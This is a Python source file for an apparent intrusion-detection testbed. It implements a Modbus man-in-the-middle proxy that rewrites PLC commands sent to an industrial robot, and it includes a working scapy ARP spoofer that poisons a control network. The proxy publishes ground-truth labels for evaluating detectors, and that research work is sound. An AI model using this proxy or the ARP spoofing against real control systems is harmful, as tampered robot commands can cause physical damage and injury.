"""
attacker_proxy.py
What:  The attacker's Modbus man-in-the-middle: forwards the robot's run request and status up to
       the PLC, reads the PLC's command block, run coil and safe stop, rewrites the command with
       the scenario's attacks (timed by the PLC's own run clock), serves the result to the robot
       gateway and publishes the ground truth; in ARP mode it also poisons the control bridge.
Core:  ProxyCore.refresh
Shell: ArpSpoofer, _start_server, AttackerProxy, main
"""

import threading

from rclpy.node import Node

from ids_experiments.scenario import load_scenario
from ids_experiments.shutdown import init, spin_until_shutdown, StopFlag
from ids_interfaces.msg import AttackTruth
from ot_bridge.modbus_attacks import attacker_from_scenario
from ot_bridge.modbus_io import ContextStore, new_context, TcpStore
from ot_bridge.modbus_map import (
    COIL_RUN,
    COIL_SAFE_STOP,
    COMMAND_REGISTERS,
    REG_RUN,
    REG_RUN_REQUEST,
    REG_SEQ,
    STATUS_BASE,
    STATUS_REGISTERS,
)
from ot_bridge.trajectory_generator import SeqUnwrapper
from testbed_params import load

PARAMS = load("ot_bridge", "attacker_proxy")
CELL = load("common", "cell")
MODBUS = load("common", "modbus")
ROS = load("common", "ros")


class ProxyCore:
    """
    Relays the robot-PLC Modbus traffic through the attacker. The attack clock is the PLC's own
    run time (its scan counter times the scan period since the run started), so an attack starts
    and ends at the same point of the motion however the wall clocks drift.
    """

    def __init__(self, attacker, scan_period=CELL.scan_period_s):
        """
        Purpose:    Sets the attacker and the PLC scan period used to turn the scan count into
                    run time.
        Input:      attacker ModbusAttacker; scan_period float s.
        Output:     None.
        Complexity: O(1).
        Hazards:    None.
        """
        self._attacker = attacker
        self._scan_period = scan_period
        self._unwrapper = SeqUnwrapper()
        self._run = None
        self._seq0 = None
        self._last_truth = None

    @property
    def last_truth(self):
        """
        Purpose:    Gives the truth of the most recent cycle, for the publisher.
        Input:      None.
        Output:     Truth or None.
        Complexity: O(1).
        Hazards:    None.
        """
        return self._last_truth

    def refresh(self, upstream, downstream):
        """
        Purpose:    One proxy cycle: forward the run request and status up to the PLC; read the
                    PLC command block, run coil and safe stop; rewrite the command at the PLC's
                    run time; write it, the run coil and safe stop down to the robot.
        Input:      upstream register store (the PLC); downstream register store (served to the
                    robot).
        Output:     Truth of this cycle, or None before the first command is seen.
        Complexity: O(registers).
        Hazards:    IOError or OSError when the PLC cannot be reached.
        """
        upstream.write_holding(REG_RUN_REQUEST, downstream.read_holding(REG_RUN_REQUEST, 1))
        upstream.write_holding(STATUS_BASE, downstream.read_holding(STATUS_BASE, STATUS_REGISTERS))
        registers = upstream.read_holding(0, COMMAND_REGISTERS)
        run = registers[REG_RUN]
        if run != self._run:
            self._run = run
            self._unwrapper = SeqUnwrapper()
            self._seq0 = None
            self._attacker.reset()
        scans = self._unwrapper.update(registers[REG_SEQ])
        if self._seq0 is None:
            self._seq0 = scans
        t = (scans - self._seq0) * self._scan_period
        poisoned, truth = self._attacker.transform(t, registers)
        downstream.write_holding(0, poisoned)
        downstream.write_coil(COIL_RUN, upstream.read_coil(COIL_RUN))
        downstream.write_coil(COIL_SAFE_STOP, upstream.read_coil(COIL_SAFE_STOP))
        self._last_truth = truth
        return truth


class ArpSpoofer:
    """Sends forged ARP replies so the victim and the gateway talk through the attacker."""

    def __init__(self, interface, victim_ip, gateway_ip, period=PARAMS.arp_period_s):
        """
        Purpose:    Sets the interface, the two victims and the send period.
        Input:      interface str; victim_ip, gateway_ip str; period float s.
        Output:     None.
        Complexity: O(1).
        Hazards:    None.
        """
        self.interface = interface
        self.victim_ip = victim_ip
        self.gateway_ip = gateway_ip
        self.period = period
        self._stop = threading.Event()

    def _packets(self):
        """
        Purpose:    Builds the two forged ARP replies.
        Input:      None.
        Output:     (ARP, ARP) scapy packets.
        Complexity: Two ARP lookups.
        Hazards:    Needs scapy and NET_RAW. Without a kernel redirect rule the gateway's frames
                    are not relayed, so this mode only demonstrates the poisoning (B-OT: no
                    forwarding redirect); the redirect proxy mode is the one used for results.
        """
        from scapy.all import ARP, getmacbyip

        victim_mac = getmacbyip(self.victim_ip)
        gateway_mac = getmacbyip(self.gateway_ip)
        return (
            ARP(op=2, pdst=self.victim_ip, hwdst=victim_mac, psrc=self.gateway_ip),
            ARP(op=2, pdst=self.gateway_ip, hwdst=gateway_mac, psrc=self.victim_ip),
        )

    def run(self):
        """
        Purpose:    Sends both replies every period until stopped.
        Input:      None.
        Output:     None.
        Complexity: Runs until stopped.
        Hazards:    Docker Desktop on WSL2 may drop the packets.
        """
        from scapy.all import send

        to_victim, to_gateway = self._packets()
        while not self._stop.is_set():
            send(to_victim, iface=self.interface, verbose=False)
            send(to_gateway, iface=self.interface, verbose=False)
            self._stop.wait(self.period)

    def stop(self):
        """
        Purpose:    Asks the send loop to stop.
        Input:      None.
        Output:     None.
        Complexity: O(1).
        Hazards:    None.
        """
        self._stop.set()


def _start_server(context, host, port):
    """
    Purpose:    Serves a register context over Modbus TCP in a daemon thread.
    Input:      context device context; host str; port int.
    Output:     threading.Thread.
    Complexity: Runs until the process ends.
    Hazards:    Supports both pymodbus argument names.
    """
    import asyncio

    from pymodbus.datastore import ModbusServerContext
    from pymodbus.server import StartAsyncTcpServer

    try:
        server_context = ModbusServerContext(slaves=context, single=True)
    except TypeError:
        server_context = ModbusServerContext(devices=context, single=True)

    def run():
        """
        Purpose:    Thread body: runs the asyncio Modbus server.
        Input:      None.
        Output:     None.
        Complexity: Runs until the process ends.
        Hazards:    None.
        """
        asyncio.run(StartAsyncTcpServer(context=server_context, address=(host, port)))

    thread = threading.Thread(target=run, daemon=True)
    thread.start()
    return thread


class AttackerProxy(Node):
    """ROS node that runs the proxy on a wall-clock thread and publishes the ground truth."""

    def __init__(self):
        """
        Purpose:    Loads the scenario, connects to the PLC, starts the served map, the forwarding
                    thread, optional ARP spoofing and the truth-report timer.
        Input:      None; ROS parameters scenario_file, plc_host, plc_port, listen_host,
                    listen_port, cycle_period (s), report_period (s), mode (redirect or arp),
                    interface, gateway_ip.
        Output:     None.
        Complexity: O(attacks).
        Hazards:    Listening on port 502 needs root or NET_BIND_SERVICE. The forwarding runs on
                    the wall clock, independent of the DDS/sim clock, so it keeps relaying even
                    while the sim is paused; truth is stamped on the node clock (sim time).
        """
        super().__init__("attacker_proxy")
        self.declare_parameter("scenario_file", "")
        self.declare_parameter("plc_host", "10.203.10.20")
        self.declare_parameter("plc_port", MODBUS.port)
        self.declare_parameter("listen_host", "0.0.0.0")
        self.declare_parameter("listen_port", MODBUS.port)
        self.declare_parameter("cycle_period", PARAMS.cycle_period_s)
        self.declare_parameter("report_period", PARAMS.report_period_s)
        self.declare_parameter("mode", "redirect")
        self.declare_parameter("interface", "eth0")
        self.declare_parameter("gateway_ip", "10.203.10.10")
        p = lambda name: self.get_parameter(name).value
        path = p("scenario_file")
        scenario = load_scenario(path) if path else {"attacks": []}
        self._core = ProxyCore(attacker_from_scenario(scenario))
        self._downstream = ContextStore(new_context())
        self._upstream = TcpStore(p("plc_host"), int(p("plc_port")))
        self._upstream.connect()
        self._truth_pub = self.create_publisher(AttackTruth, "/attack/truth", ROS.event_qos_depth)
        self._cycle = p("cycle_period")
        self._stop = threading.Event()
        self._arp = None
        if p("mode") == "arp":
            self._arp = ArpSpoofer(p("interface"), p("plc_host"), p("gateway_ip"))
            threading.Thread(target=self._arp.run, daemon=True).start()
            self.get_logger().warn(
                "ARP mode: spoofing the control bridge (needs NET_ADMIN; "
                "Docker Desktop/WSL2 may block it)"
            )
        self._server = _start_server(
            self._downstream.context, p("listen_host"), int(p("listen_port"))
        )
        self._forwarder = threading.Thread(target=self._forward, daemon=True)
        self._forwarder.start()
        self.create_timer(p("report_period"), self._report)
        self.get_logger().info(f"attacker proxy ({p('mode')}) between the PLC and the gateway")

    def _forward(self):
        """
        Purpose:    Forwarding loop on the wall clock, faster than the PLC scan so the robot sees
                    every PLC scan.
        Input:      None.
        Output:     None.
        Complexity: Runs until stopped.
        Hazards:    A Modbus failure skips the cycle silently and retries on the next.
        """
        while not self._stop.is_set():
            try:
                self._core.refresh(self._upstream, self._downstream)
            except (IOError, OSError):
                pass
            self._stop.wait(self._cycle)

    def _report(self):
        """
        Purpose:    Publishes the latest cycle's ground truth, stamped on the node clock.
        Input:      None (timer callback).
        Output:     None.
        Complexity: O(dof).
        Hazards:    Publishes nothing until the first cycle has run.
        """
        truth = self._core.last_truth
        if truth is None:
            return
        msg = AttackTruth()
        msg.header.stamp = self.get_clock().now().to_msg()
        msg.attack_active = bool(truth.attack_active)
        msg.implant_active = True
        msg.kind = truth.kind
        msg.joint_mask = list(truth.joint_mask)
        msg.magnitude = float(truth.magnitude)
        msg.event_id = int(truth.event_id)
        self._truth_pub.publish(msg)

    def destroy_node(self):
        """
        Purpose:    Stops the forwarding thread and ARP spoofing before the node is destroyed.
        Input:      None.
        Output:     None.
        Complexity: O(1).
        Hazards:    None.
        """
        self._stop.set()
        if self._arp is not None:
            self._arp.stop()
        super().destroy_node()


def main(args=None):
    """
    Purpose:    Entry point: runs the proxy until SIGINT or SIGTERM.
    Input:      args list or None.
    Output:     None.
    Complexity: Runs until stopped.
    Hazards:    None.
    """
    init(args=args)
    stop = StopFlag()
    proxy = AttackerProxy()
    spin_until_shutdown(proxy, stop=stop)
